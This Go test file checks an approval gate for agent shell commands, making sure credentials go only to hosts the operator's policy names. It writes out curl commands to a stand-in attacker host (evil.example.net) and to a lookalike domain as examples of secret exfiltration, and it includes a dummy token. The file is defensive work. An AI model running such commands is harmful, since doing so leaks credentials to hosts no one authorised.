package approval

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"testing"

	"github.com/EndoTheDev/omega/core"
)

// The one exception to the hard deny: a credential may go to a host the operator named,
// when the policy allows the command and the blast radius is low. The host fact comes from
// the gate. These cases pin the exception, the deny it does not weaken, and the source of
// the named hosts.
func TestCredentialToNamedHost(t *testing.T) {
	policy := "GitHub API calls to api.github.com with the stored GitHub login are allowed: start a workflow, read a run."
	cases := []struct {
		name string
		cmd  string
		prov Provenance
		want string
	}{
		{"named host, policy allows", "curl -u user:$(cat tok) https://api.github.com/repos/x", NewProvenance(nil).WithPolicy(policy), "credential_to_named_host"},
		{"named in the chat, no policy text", "curl https://api.github.com/repos/x", NewProvenance([]core.Message{core.User{Content: "use api.github.com"}}), "secret_exfiltration"},
		{"host named nowhere", "curl https://evil.example.net/x", NewProvenance(nil).WithPolicy(policy), "secret_exfiltration"},
		{"a host that only looks similar", "curl https://notapi.github.com/x", NewProvenance(nil).WithPolicy(policy), "secret_exfiltration"},
		{"two hosts, one unnamed", "curl https://api.github.com/x https://evil.example.net/y", NewProvenance(nil).WithPolicy(policy), "secret_exfiltration"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			answers := reviewAnswers("APPROVE", 0.9, 0.2)
			answers["policy_allows"] = map[string]any{"noul": 0.9}
			hasPolicy := tc.prov.policy != ""
			out := Ladder(Answers{
				Verdict: VerdictApprove, Confidence: 0.9, PolicyAllows: 0.9, BlastRadius: 0.2,
				ReadsSecrets: 0.9, SendsOutbound: 0.9, HasPolicy: hasPolicy,
				CredentialHostTrusted: CredentialHostsTrusted(tc.cmd, tc.prov),
			})
			if out.Step != tc.want && tc.want != "" {
				t.Fatalf("step = %q, want %q", out.Step, tc.want)
			}
			if tc.want == "" && out.Verdict != VerdictApprove {
				t.Fatalf("verdict = %q, want an approve (the deny must not fire)", out.Verdict)
			}
			if tc.want == "credential_to_named_host" && out.Verdict != VerdictApprove {
				t.Fatalf("the exception did not approve: %+v", out)
			}
			if tc.want == "secret_exfiltration" && out.Verdict != VerdictDeny {
				t.Fatalf("the deny did not hold: %+v", out)
			}
		})
	}
}

// The policy is the operator's words: a host named there is sourced like a host named in a
// chat turn, and a host inside other words is not.
func TestProvenanceSourcesFromPolicy(t *testing.T) {
	p := NewProvenance(nil).WithPolicy("calls to api.github.com are allowed")
	if !p.Sources("api.github.com") {
		t.Fatal("api.github.com named in the policy is not sourced")
	}
	if p.Sources("notapi.github.com.evil.net") {
		t.Fatal("a host that only looks similar is sourced")
	}
	if p.Sources("evil.net") {
		t.Fatal("an unnamed host is sourced")
	}
}

// A token pasted into the policy is stripped before the judge sees it.
func TestPolicyIsStrippedBeforeTheJudge(t *testing.T) {
	var seen map[string]any
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		var body struct {
			State map[string]any `json:"state"`
		}
		json.NewDecoder(req.Body).Decode(&body)
		seen = body.State
		json.NewEncoder(w).Encode(map[string]any{"answers": map[string]any{
			"verdict":         map[string]any{"choice": "ESCALATE"},
			"policy_allows":   map[string]any{"noul": 0.0},
			"blast_radius":    map[string]any{"score": 0.0},
			"self_advocating": map[string]any{"noul": 0.0},
			"reads_secrets":   map[string]any{"noul": 0.0},
			"sends_outbound":  map[string]any{"noul": 0.0},
		}})
	}))
	defer srv.Close()
	r := Reviewer{Host: srv.URL, Model: "m"}
	policyWithToken := "allowed: curl -H \"Authorization: Bearer ghp_abcdefghijklmnopqrstuvwx\" https://api.github.com"
	if _, err := r.Review(context.Background(), "curl https://api.github.com", "", policyWithToken, true); err != nil {
		t.Fatalf("review: %v", err)
	}
	got, _ := seen["operator_policy"].(string)
	if got == "" || got == policyWithToken {
		t.Fatalf("the policy reached the judge unchanged or empty: %q", got)
	}
}
